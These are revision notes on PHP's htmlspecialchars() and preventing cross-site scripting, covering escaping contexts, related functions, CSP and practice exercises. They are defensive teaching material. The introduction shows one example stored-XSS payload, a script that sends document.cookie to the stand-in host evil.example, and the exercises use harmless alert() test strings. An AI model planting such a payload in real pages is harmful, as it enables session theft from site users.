# `htmlspecialchars()` & XSS (Output Escaping)

> Revision notes for core PHP. Behaviour checked on **PHP 8.4.27**.
> Used in: the JobTrack navbar partial (labels and hrefs), and every page from Milestone 4 on.
> Docs: [htmlspecialchars](https://www.php.net/manual/en/function.htmlspecialchars.php) · [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)

---

## 1. The problem: the browser can't tell your HTML from your data
When PHP outputs a value into a page, the browser sees **one stream of text**. If the value contains HTML characters, the browser **treats them as HTML**.

Imagine a JobTrack user types this as a company name:
`<script>fetch('https://evil.example/?c='+document.cookie)</script>`

If you echo it as is, the browser **runs that script** for everyone who views the list. It could steal session cookies, change the page, or submit forms as the victim.

This is **XSS: Cross-Site Scripting**, one of the most common web vulnerabilities (part of OWASP Top 10 "Injection").
- **Stored XSS:** the evil value is saved (database or JSON file) and shown to others later. That's the JobTrack risk.
- **Reflected XSS:** the evil value comes from the URL or form and is echoed straight back (e.g. a search page printing "Results for: …").
- **DOM XSS:** JavaScript inserts untrusted data with `innerHTML`. That's a JS problem; the fix there is `textContent`.

---

## 2. The fix: escape on output
`htmlspecialchars()` converts the **5 characters that have special meaning in HTML** into **HTML entities**. The browser then *displays* them as text instead of *interpreting* them.

| Character | Becomes | Why it's dangerous |
|---|---|---|
| `&` | `&amp;` | Starts an entity |
| `<` | `&lt;` | Opens a tag |
| `>` | `&gt;` | Closes a tag |
| `"` | `&quot;` | Ends a double-quoted attribute |
| `'` | `&#039;` (or `&apos;` with `ENT_HTML5`) | Ends a single-quoted attribute |

Verified: `<b>Tom & "Jerry" 'x'</b>` → `&lt;b&gt;Tom &amp; &quot;Jerry&quot; &#039;x&#039;&lt;/b&gt;`
The browser **shows** `<b>Tom & "Jerry" 'x'</b>` as plain text, and no bold tag is created.

**The data isn't changed or lost.** It's encoded for *this context* (HTML), and the user sees exactly what they typed.

---

## 3. The signature
`htmlspecialchars(string $string, int $flags = ENT_QUOTES | ENT_SUBSTITUTE | ENT_HTML401, ?string $encoding = null, bool $double_encode = true): string`

| Parameter | Meaning |
|---|---|
| `$string` | The text to escape. **Must be a string**: passing `null` gives a *Deprecated* warning (8.1+); ints are converted to strings |
| `$flags` | **Since PHP 8.1 the defaults are safe**: `ENT_QUOTES` (escape both `"` and `'`) + `ENT_SUBSTITUTE` (replace invalid UTF-8 with � instead of returning an empty string) + `ENT_HTML401`. Before 8.1, single quotes were **not** escaped by default, so old tutorials pass `ENT_QUOTES` explicitly |
| `$encoding` | `null` uses `default_charset` (UTF-8). Fine as is |
| `$double_encode` | `true` (default): an existing `&amp;` becomes `&amp;amp;`. `false`: leaves existing entities alone. Keep the default, and escape **once**, at output |

Verified extras:
- Invalid UTF-8 bytes become `�` (thanks to `ENT_SUBSTITUTE`). Without it, you'd get `""`, and the data would silently vanish.
- `htmlspecialchars("&amp;")` → `&amp;amp;`. This is the **double-escaping** bug you get if you escape on input **and** on output.

---

## 4. Where to escape: the golden rule
> **Escape late: at output, for the context you're outputting into. Validate early: at input.**

- **Don't** escape before saving to the file or database. Store the raw value. Otherwise:
  - you double-escape on display (`&amp;amp;`)
  - the stored data is polluted for non-HTML uses (JSON API, CSV export, emails, search)
- **Do** escape at the exact moment a value goes into HTML: `<?= htmlspecialchars($value) ?>`.
- **Validation** (is this a valid email? a status from the allowed list? a date?) is a different job, done at input. It reduces bad data, but it's **not** a replacement for escaping.

**What to escape:** every value that isn't a literal you typed in the template. That includes data from users, the database, files, APIs, `$_GET`/`$_POST`/`$_SERVER`, and even "your own" config, because habits beat judgment. The navbar labels are hard-coded today, but escaping them means the template stays safe when they come from a database later.

### Tip: a short helper
Writing `htmlspecialchars` 50 times is tedious, so most projects define a tiny helper function named `e()` that returns the escaped string. **Laravel does exactly this**: `{{ $value }}` in Blade compiles to `e($value)`, which calls `htmlspecialchars`. `{!! $value !!}` outputs raw, unescaped HTML, which is dangerous with user data. You'll write your own helper in Milestone 2 (functions).

---

## 5. Contexts: `htmlspecialchars` is for HTML only
Escaping depends on **where** the value lands. `htmlspecialchars` covers:

| Context | Safe with `htmlspecialchars`? | Notes |
|---|---|---|
| Between tags: `<td>VALUE</td>` | ✅ Yes | The main use |
| Inside a **quoted** attribute: `value="VALUE"` | ✅ Yes | **Always quote attributes** |
| **Unquoted** attribute: `value=VALUE` | ❌ No | A space or `=` can break out. Always quote |
| URL in `href` / `src` | ⚠️ Not enough on its own | `javascript:alert(1)` contains no special chars, so it passes through unchanged (verified). **Validate the scheme** (only `http`/`https`, or relative paths) **and** escape |
| A piece of a URL (a query value) | Use `rawurlencode()` / `http_build_query()` first, then `htmlspecialchars` for the attribute | Two layers for two contexts |
| Inside `<script>` (a JS value) | ❌ No | Use `json_encode($value, JSON_HEX_TAG \| JSON_HEX_AMP \| JSON_HEX_APOS \| JSON_HEX_QUOT)`, or better, put the data in a `data-*` attribute (escaped) and read it from JS |
| Inside `<style>` / `style=""` | ❌ No | Don't put user data in CSS |
| Event attributes (`onclick="…"`) | ❌ No | Never put user data in these |
| SQL | ❌ Totally different problem | Use **prepared statements** (Milestone 10). Escaping HTML does nothing for SQL injection |

---

## 6. Related functions: know the differences
| Function | What it does | Use for XSS? |
|---|---|---|
| `htmlspecialchars()` | Escapes the 5 special chars | ✅ **The standard choice** |
| `htmlentities()` | Escapes **every** character that has a named entity (`é` → `&eacute;`, `©` → `&copy;`) | Works, but unnecessary with UTF-8 pages and makes the output bigger |
| `htmlspecialchars_decode()` / `html_entity_decode()` | Reverse the conversion | Rarely needed. A smell if you're decoding to re-display |
| `strip_tags()` | Removes tags **from** the string | ❌ **Not an XSS defence**: it can be bypassed, it changes the user's data, and it does nothing for attribute contexts |
| `filter_var(..., FILTER_SANITIZE_SPECIAL_CHARS)` | Similar to escaping, but at input time | Prefer escaping at output |
| `addslashes()` | Backslash-escapes quotes | ❌ Not for HTML, ❌ not for SQL |

**When you *need* to allow some HTML** (e.g. users write formatted notes): don't try to filter it yourself. Use a proper HTML sanitiser library (e.g. HTML Purifier, or the `symfony/html-sanitizer` package), or store Markdown and render it with a safe converter.

---

## 7. Other layers of defence (later milestones)
- **Content-Security-Policy (CSP)** header: tells the browser which scripts may run. A second line of defence if escaping is missed somewhere.
- **`HttpOnly` cookies** (Milestone 5/11): JavaScript can't read the session cookie, so XSS can't steal it directly.
- **Templating engines that escape by default** (Blade, Twig) make safe the default and unsafe the explicit exception.

---

## 8. Gotchas checklist
1. Escape at **output**, not input. Store raw data.
2. Always **quote attributes**.
3. `href` / `src` with user URLs: validate the scheme too; `javascript:` passes `htmlspecialchars` untouched.
4. Don't double-escape (`&amp;amp;` on screen means you escaped twice).
5. Passing `null` is deprecated. Convert or coalesce first (`$value ?? ''`).
6. `strip_tags` is not security.
7. JS contexts need `json_encode` with the `JSON_HEX_*` flags, not `htmlspecialchars`.
8. In JS, use `textContent`, not `innerHTML`, for untrusted data.
9. `htmlspecialchars` does nothing for SQL injection. Use prepared statements.

---

## 9. Interview questions
1. What is XSS? Explain stored vs reflected vs DOM-based.
2. What does `htmlspecialchars` convert, and why those characters?
3. Why escape on output rather than on input?
4. `htmlspecialchars` vs `htmlentities` vs `strip_tags`?
5. Is `htmlspecialchars` enough for a user-supplied URL in `href`? Why not?
6. How do you safely pass PHP data into JavaScript?
7. How does Laravel Blade protect against XSS, and how can you accidentally turn that protection off?
8. What changed in `htmlspecialchars`'s default flags in PHP 8.1?
9. Name two defences besides escaping (CSP, HttpOnly cookies).

> My answers:
>
> 1.

---

## 10. Practice
1. Create a throwaway page with an array of "company names" that includes `<b>bold</b>`, `<script>alert('hi')</script>`, `Tom & Jerry` and `O'Reilly`. Output it **without** escaping, then **with** it. Look at the page and at View Source (Ctrl+U) for both.
2. Put the same values inside an input's `value="…"` attribute, with and without escaping, and with and without quotes. Find which ones break out.
3. Put `javascript:alert(1)` into a link's `href` with escaping and click it. Then work out how to reject it (look up `parse_url` and `PHP_URL_SCHEME`).
4. Escape a value twice and see the `&amp;amp;` bug for yourself.
